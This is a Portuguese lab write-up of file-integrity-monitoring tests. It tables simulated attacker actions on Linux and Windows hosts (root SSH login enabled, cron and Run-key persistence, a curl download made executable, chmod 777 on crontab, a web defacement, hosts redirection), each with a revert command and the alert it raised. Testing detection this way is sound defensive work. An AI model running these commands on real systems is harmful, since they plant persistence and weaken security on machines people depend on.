# Fase 2 — Cenários de File Integrity Monitoring

**Objetivo:** simular alterações que um atacante faria e confirmar que o FIM responde: o que mudou, quando, quem mudou e com qual processo.

Configuração usada: [`configs/manager/shared/`](../configs/manager/shared/). Antes de cada teste, foi feito backup do arquivo alterado (`cp -a`).

## Linux (srv-app01 e srv-web01) — 21/11/2026

Executado com o usuário `fabio.adm`, para o *who-data* registrar um usuário real.

| # | Cenário | Comando | Reversão | Alerta registrado |
| --- | --- | --- | --- | --- |
| 1 | Alteração do `sshd_config` | `sudo sed -i 's/^#PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config` | `sudo sed -i 's/^PermitRootLogin yes/#PermitRootLogin prohibit-password/' /etc/ssh/sshd_config` | Diff, usuário, processo `sed` |
| 2 | Persistência via cron | `echo '*/5 * * * * root /tmp/x.sh' \| sudo tee /etc/cron.d/atualizacao` | Cenário 5 | Arquivo criado |
| 3 | Ferramenta em `/tmp` | `curl -s -o /tmp/ferramenta http://10.10.10.40/ && chmod +x /tmp/ferramenta` | `rm -f /tmp/ferramenta` | Criação e mudança de permissão |
| 4 | Permissão perigosa | `sudo chmod 777 /etc/crontab` | `sudo chmod 600 /etc/crontab` (padrão CIS) | Permissão antes/depois |
| 5 | Exclusão | `sudo rm /etc/cron.d/atualizacao` | — | Arquivo excluído |
| 6 | Defacement (srv-web01) | `echo '<h1>Hacked</h1>' \| sudo tee -a /usr/share/nginx/html/index.html` | `sudo sed -i '/<h1>Hacked<\/h1>/d' /usr/share/nginx/html/index.html` | Diff da página, processo `tee` |

## Windows (ws-financeiro01) — 22/11/2026

| # | Cenário | Comando | Reversão | Alerta registrado |
| --- | --- | --- | --- | --- |
| 1 | Redirecionamento via `hosts` | `Add-Content ...\etc\hosts "10.10.10.50 intranet.novatech.local"` | Remover a linha e `ipconfig /flushdns` | Diff, processo `powershell.exe` |
| 2 | Persistência na pasta Startup | `New-Item "...\Startup\update.bat" -Value "calc.exe"` | `Remove-Item` | Arquivo criado |
| 3 | Persistência na chave Run | `New-ItemProperty ...\Run -Name Updater -Value "C:\Users\Public\upd.exe"` | `Remove-ItemProperty ... -Name Updater` | Valor criado (na varredura seguinte) |

## Campos analisados em cada alerta

`syscheck.path` · `syscheck.event` · `syscheck.diff` · `syscheck.audit.user.name` · `syscheck.audit.process.name` · `syscheck.perm_before` / `syscheck.perm_after`

## Observações

- As reversões também geram alertas: mudanças legítimas de correção ficam registradas como as maliciosas.
- No Windows, a chave `Run` só aparece na varredura agendada (10 min), enquanto o Sysmon (evento 13) registra a mesma alteração na hora. Essa diferença é a base da regra DET-003.

**Evidências:** prints em `docs/img/fase2/`.
